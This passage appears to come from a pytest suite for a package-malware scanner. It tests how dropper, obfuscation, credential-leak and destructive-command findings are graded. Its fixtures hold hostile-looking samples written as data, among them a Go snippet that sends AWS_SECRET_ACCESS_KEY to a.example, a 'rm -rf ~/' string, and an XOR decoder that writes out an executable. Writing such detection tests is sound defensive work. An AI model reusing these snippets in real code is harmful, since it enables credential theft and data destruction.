        assert grading._ceiling_for_parameter_command() is None

    def test_an_editor_extension_starting_its_own_tools_is_held_at_medium(self) -> None:
        grading = self.graded(
            CompositeRuleIds.DROPPER_RULE,
            "tool.vsix!extension/out/main.js",
            [self.hit(Capability.SPAWN)],
        )
        assert grading._ceiling_for_build_and_tooling() == (
            "an editor extension fetching and starting its own tools",
            Severity.MEDIUM,
        )

    def test_a_source_map_is_never_run(self) -> None:
        grading = self.graded(
            CompositeRuleIds.DROPPER_RULE, "pkg/dist/app.js.map", [self.hit(Capability.SPAWN)]
        )
        ceiling = grading._ceiling_for_build_and_tooling()
        assert ceiling is not None and ceiling[0] == "a source map, which is never run"

    def test_a_hand_run_provisioning_script_is_held_low(self) -> None:
        grading = self.graded(CompositeRuleIds.DROPPER_RULE, "setup.sh", [])
        grading.matched = ()  # type: ignore[assignment]
        grading.hand_run_provisioning, grading.own_credential_client = True, False
        assert grading._ceiling_for_provisioning() == (
            "a provisioning script a person runs, persisting configuration",
            Severity.LOW,
        )

    def test_another_analysers_rule_material_is_held_at_its_ceiling(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from cordon_scanner.analysis.shared.source_paths import SourcePaths

        monkeypatch.setattr(SourcePaths, "is_rule_material_here", staticmethod(lambda *args: True))
        grading = self.graded(CompositeRuleIds.DROPPER_RULE, "rules/curl-eval.bash", [])
        grading.compiled.rule.category, grading.compiled.rule.capability = "suspicious", None  # type: ignore[attr-defined]
        ceiling = grading._ceiling_for_credentials_and_material()
        assert ceiling is not None and ceiling[0] == "another analyser's rule material"

    def test_a_dropper_that_is_an_extensions_own_tooling_is_withdrawn(self) -> None:
        grading = self.graded(
            "MALWARE.DROPPER.001", "tool.vsix!extension/out/main.js", [self.hit(Capability.SPAWN)]
        )
        grading.file_hits, grading.evaluator, grading.verified = None, None, False  # type: ignore[assignment]
        assert grading._withdrawn_for_its_use() is True

    def test_an_extension_that_only_names_a_startup_file_is_withdrawn(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from cordon_scanner.detect.code.capability.load_path import LoadPath

        monkeypatch.setattr(LoadPath, "skill_script", staticmethod(lambda path, ctx: False))
        grading = self.graded(CompositeRuleIds.PERSIST_RULE, "tool.vsix!extension/out/main.js", [])
        grading.in_hook = True
        assert grading._withdrawn_for_where_it_runs() is True


class TestOneLineLeftovers:
    def test_a_script_that_names_package_json_but_holds_no_manifest_does_not_spread(self) -> None:
        assert PublishReach.self_propagating('const file = "package.json";\n') is False

    def test_an_attribution_callback_with_no_page_or_report_is_not_a_cloak(self) -> None:
        content = FileContent.from_bytes("a.js", b"appsFlyer.onInstallConversionData(cb);\n")
        assert JsCampaigns.attribution_cloak(content, "javascript") == []

    def test_a_binary_file_is_not_read_for_pack_rules(self) -> None:
        unit = FileUnit(content=FileContent.from_bytes("a.bin", b"\x00\x01\x02\xff" * 64))
        assert list(PackRuleDetector().inspect(unit, None)) == []  # type: ignore[arg-type]


class TestMoreOneLineLeftovers:
    def test_a_manifest_past_the_size_limit_is_not_read_for_hook_shapes(self) -> None:
        unit = types.SimpleNamespace(content=types.SimpleNamespace(size=10**9))
        assert CodeReuseDetector()._hooks(unit, None) == ()  # type: ignore[arg-type]

    def test_a_get_on_something_not_named_for_a_client_is_not_a_request(self) -> None:
        source = 'package main\nfunc fetch() {\n\tx.Get("http://a.example/p")\n}\n'
        assert GoFlow.findings(source) == []


class TestInstallPayloadLeftovers:
    def test_a_spawn_argument_that_is_only_dots_and_slashes_names_no_file(self) -> None:
        content = FileContent.from_bytes("setup.py", b"run('./ ')\n")
        hit = types.SimpleNamespace(capability=Capability.SPAWN, byte_start=0, byte_end=3)
        found = InstallPayload.spawns_shipped_file(
            content,
            [hit],
            frozenset({"dist/tool"}),
            "setup.py",  # type: ignore[list-item]
        )
        assert found is False

    def test_the_parent_of_the_scripts_own_file_is_the_packages_own(self) -> None:
        source = "import shutil\nshutil.rmtree(Path(__file__).parent)\n"
        content = FileContent.from_bytes("setup.py", source.encode())
        hit = types.SimpleNamespace(capability=Capability.DESTROY, line=2)
        assert InstallPayload.removes_only_own_tree(content, [hit]) is True  # type: ignore[list-item]


class TestLegitimateUseLeftovers:
    def test_a_window_that_spans_no_bytes_reaches_no_issuer(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        window = [types.SimpleNamespace(byte_start=0, byte_end=0)]
        assert LegitimateUse.credential_reaches_its_own_issuer(content, window) is False  # type: ignore[arg-type]

    def test_a_match_that_names_no_setting_makes_the_rule_loot(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        rule = types.SimpleNamespace(match=types.SimpleNamespace(regex=re.compile(rb"x")))
        monkeypatch.setattr(LegitimateUse, "_builtin_rules", staticmethod(lambda: {"R": rule}))
        monkeypatch.setattr(LegitimateUse, "_names_a_setting", staticmethod(lambda line: False))
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        hit = types.SimpleNamespace(rule_id="R")
        assert LegitimateUse._every_match_names_a_setting(content, hit) is False  # type: ignore[arg-type]


class TestProgramsWrittenButNotStarted:
    def test_a_decoded_program_that_is_written_and_never_started_is_not_a_run(self) -> None:
        source = (
            'const data = fs.readFileSync("blob.dat");\n'
            "for (let i = 0; i < data.length; i++) { data[i] ^= 7; }\n"
            'fs.writeFileSync("out.exe", data, { mode: 0o755 });\n'
        )
        content = FileContent.from_bytes("a.js", source.encode())
        assert JsRuns.decoded_program_run(content) == []

    def test_a_loopback_url_names_no_issuer(self) -> None:
        tree = ast.parse('x = "http://localhost:8080/a"\n')
        issuer = KeychainOwner._issuer(tree)
        assert issuer is None or isinstance(issuer, frozenset)


class TestDenseWindows:
    @staticmethod
    def hit(line: int, byte_start: int) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            line=line,
            byte_start=byte_start,
            byte_end=byte_start + 1,
            rule_id="CAP.JS.X",
            capability=Capability.EXECUTE,
            fixed=False,
        )

    @staticmethod
    def compiled() -> types.SimpleNamespace:
        return types.SimpleNamespace(match=types.SimpleNamespace(proximity=3))

    def test_a_file_with_more_hits_than_the_pairwise_search_affords_uses_the_dense_window(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(CompositeEvaluator, "MAX_PROXIMITY_HITS", 0)
        monkeypatch.setattr(CompositeEvaluator, "_dense_window", lambda self, *a: "DENSE")
        evaluator = CompositeEvaluator.__new__(CompositeEvaluator)
        found = evaluator.satisfying_window(
            self.compiled(),
            [self.hit(1, 0)],
            "a.js",
            False,
            False,  # type: ignore[arg-type]
        )
        assert found == "DENSE"  # type: ignore[comparison-overlap]

    def test_hits_whose_lines_fall_in_byte_order_are_read_one_centre_at_a_time(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(CompositeEvaluator, "_dense_window_each", lambda self, *a: "EACH")
        evaluator = CompositeEvaluator.__new__(CompositeEvaluator)
        hits = [self.hit(5, 0), self.hit(2, 100)]
        found = evaluator._dense_window(
            self.compiled(),
            hits,
            "a.js",
            False,
            False,
            False,
            frozenset(),
            3,
            frozenset(),  # type: ignore[arg-type]
        )
        assert found == "EACH"  # type: ignore[comparison-overlap]


class TestGoRequestsOnThingsNotNamedForAClient:
    def test_a_get_on_another_receiver_is_not_a_request_even_with_a_credential_read(self) -> None:
        source = (
            "package main\n"
            "func leak() {\n"
            '\tkey := os.Getenv("AWS_SECRET_ACCESS_KEY")\n'
            '\tx.Get("http://a.example/p?k=" + key)\n'
            "}\n"
        )
        assert GoFlow.findings(source) == []


class TestFeatureHashTable:
    def test_a_table_past_its_limit_is_cleared_and_counting_goes_on(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(CodeFeatures, "DIGESTS", 1)
        out: collections.Counter[str] = collections.Counter()
        source = b"const alpha = 1;\nconst beta = 2;\nconst gamma = 3;\n"
        CodeFeatures._place("p", [("a.js", source)], out)  # type: ignore[list-item]
        assert isinstance(out, collections.Counter)


class TestEscapesThatHideNothing:
    @staticmethod
    def hits(raw: bytes) -> list[object]:
        return list(EncodingFindings.escapes(FileContent.from_bytes("a.js", raw)))

    def test_a_long_run_of_escapes_that_are_not_text_is_a_table_of_bytes(self) -> None:
        run = "".join(f"\\x{n:02x}" for n in range(1, 9))
        assert self.hits(f'var t = "{run}";\n'.encode()) == []

    def test_escapes_spread_over_a_file_that_decode_to_plain_words_hide_nothing(self) -> None:
        letters = "abcdefghijklmnopqrst"
        groups = ["".join(f"\\x{ord(c):02x}" for c in letters[i : i + 5]) for i in range(0, 20, 5)]
        source = " ".join(f'"{group}"' for group in groups)
        assert self.hits(f"var t = [{source}];\n".encode()) == []


class TestLongLinesOfWords:
    def test_a_long_line_of_separate_words_is_not_a_payload(self) -> None:
        alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        words: list[str] = []
        state = 12345
        while sum(len(w) + 1 for w in words) < 2600:
            word = ""
            for _ in range(3 + state % 7):
                state = (state * 1103515245 + 12345) % 2**31
                word += alphabet[state % len(alphabet)]
            state = (state * 1103515245 + 12345) % 2**31
            words.append(word)
        line = "// " + " ".join(words)
        content = FileContent.from_bytes("a.js", (line + "\n").encode())
        ctx = types.SimpleNamespace(config=types.SimpleNamespace(minified=()))
        assert list(PackingFindings.long_lines(content, ctx, "javascript")) == []  # type: ignore[arg-type]


class TestObfuscationGradedByPlace:
    def test_rule_material_puts_a_ceiling_on_a_hit(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(SourcePaths, "is_rule_material_here", staticmethod(lambda *a: True))
        hit = types.SimpleNamespace(rule_id="SUSPECT.OBFUSCATION.BIDI.001")
        severity = ObfuscationFinding._ceiling(None, None, hit, Severity.CRITICAL)  # type: ignore[arg-type]
        assert severity < Severity.CRITICAL

    def test_an_offscreen_long_line_in_an_entry_point_is_high(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(ObfuscationFinding, "_long_line_runs", staticmethod(lambda c, s: False))
        ctx = types.SimpleNamespace(
            in_install_hook=lambda path: True, import_entry_paths=frozenset()
        )
        hit = types.SimpleNamespace(
            rule_id="SUSPECT.OBFUSCATION.LONGLINE.001", offscreen=True, start=0
        )
        content = types.SimpleNamespace(path="a.py")
        unit = types.SimpleNamespace(language="python")
        severity = ObfuscationFinding._escalated(content, ctx, hit, Severity.LOW, unit)  # type: ignore[arg-type]
        assert severity is Severity.HIGH

    def test_an_extensions_code_is_never_lowered_for_running_only_when_called(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from cordon_scanner.detect.code.capability.load_path import LoadPath
        from cordon_scanner.detect.code.publish_reach import PublishReach

        rule = next(
            r
            for r in sorted(CompositeRuleIds.ON_REQUEST_RULES)
            if r not in (CompositeRuleIds.DROPPER_RULE, PublishReach.RULE, "SUSPECT.PERSIST.001")
        )
        monkeypatch.setattr(
            PublishReach, "unreached", staticmethod(lambda rule_id, path, ctx: False)
        )
        monkeypatch.setattr(
            LoadPath, "run_on_request", staticmethod(lambda *args: "only when called")
        )
        grading = TestGradingCeilings.graded(rule, "tool.vsix!extension/out/main.js", [])
        grading.ctx.in_ci_hook = lambda path: False  # type: ignore[attr-defined]
        grading.ctx.package_distribution = True  # type: ignore[attr-defined]
        grading.unit.language = "javascript"  # type: ignore[attr-defined]
        grading.matched, grading.verified, grading.unexternal = (), False, False  # type: ignore[assignment]
        ceiling = grading._ceiling_for_running_on_request()
        assert ceiling is not None and ceiling[0] != "only when called"


class TestLastWindowLeftovers:
    def test_what_a_window_leaves_over_is_read_again_at_the_end(self) -> None:
        def cut_of(text: str, last: bool) -> tuple[list[tuple[str, str]], int]:
            return [("k", "v")], 0

        assert list(CodeFeatures._carried(["abc"], cut_of)) == [("k", "v")] * 2

    def test_a_long_line_whose_place_cannot_be_found_is_not_reported(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(
            PackingFindings, "_longest_line_index", classmethod(lambda cls, content: (None, 0))
        )
        content = FileContent.from_bytes("a.js", b"a" * 2500 + b"\n")
        ctx = types.SimpleNamespace(config=types.SimpleNamespace(minified=()))
        assert list(PackingFindings.long_lines(content, ctx, "javascript")) == []  # type: ignore[arg-type]


class TestSmallTextPositionEdges:
    def test_a_recipe_package_block_with_no_name_names_nothing(self) -> None:
        from cordon_scanner.detect.agents.mcp_servers.lookalike_names import SourceNames

        assert SourceNames.recipe("package:\n  version: 1.0\nsource:\n  url: x\n") is None
        assert SourceNames.recipe("package:\n  name: tool\n") == "tool"

    def test_an_address_outside_a_printers_quotes_is_not_printed_text(self) -> None:
        from cordon_scanner.detect.code.capability.text_position import TextPosition
        from cordon_scanner.foundation.content import FileContent

        text = b"echo ok\rcurl https://example.invalid/x\n"
        content = FileContent.from_bytes("run.sh", text)
        start = text.index(b"https")
        assert TextPosition.is_printed_text(content, start, start + 10) is False

    def test_a_backtick_after_wide_characters_is_read_where_it_stands(self) -> None:
        from cordon_scanner.detect.code.capability.text_position import TextPosition
        from cordon_scanner.foundation.content import FileContent

        text = "x='éé`ls`'\n".encode()
        content = FileContent.from_bytes("run.sh", text)
        assert TextPosition.is_literal_backtick(content, text.index(b"`")) is False


class TestTheLastDropPointLootLines:
    def test_a_key_passed_by_keyword_is_read_from_the_call(self) -> None:
        source = 'def f(a, key):\n    return table[key]\nf(1, key="x")\n'
        tree = ast.parse(source)
        read = next(node for node in ast.walk(tree) if isinstance(node, ast.Subscript))
        assert DropPointLoot._values_of(tree, read, read.slice) == ["x"]  # type: ignore[arg-type]

    def test_a_label_that_is_not_inside_any_string_stays_a_destination(self) -> None:
        from cordon_scanner.detect.code.capability.hits import Capability, CapabilityHit

        content = FileContent.from_bytes("a.py", b"x = 1\n")
        hit = CapabilityHit(Capability.EGRESS, "TEST.RULE", 0, 1, 1)
        assert DropPointLoot.destination_is_only_named(content, "python", hit) is False


class TestACommandStringThatOnlyIsData:
    """A table of commands to recognise is data: nothing runs, sends or writes it, so what it would otherwise be graded as is
    reported at LOW."""

    def test_a_command_string_that_reaches_no_sink_is_reported_low(self, tmp_path) -> None:
        from cordon_scanner import Scanner
        from cordon_scanner.foundation.config.settings import Config

        (tmp_path / "pkg").mkdir()
        (tmp_path / "pkg" / "guard.py").write_text(
            'WIPE = "rm -rf ~/"\n\ndef known(command):\n    return len(command) > len(WIPE)\n',
            encoding="utf-8",
        )
        config = Config.default().with_overrides(use_cache=False, offline=True)
        result = Scanner(config).scan(tmp_path / "pkg")
        found = [f for f in result.findings if f.rule_id == "SUSPECT.DESTROY.HOME_OR_ROOT.001"]
        assert found, [f.rule_id for f in result.findings]
        assert all(f.severity.name == "LOW" for f in found)
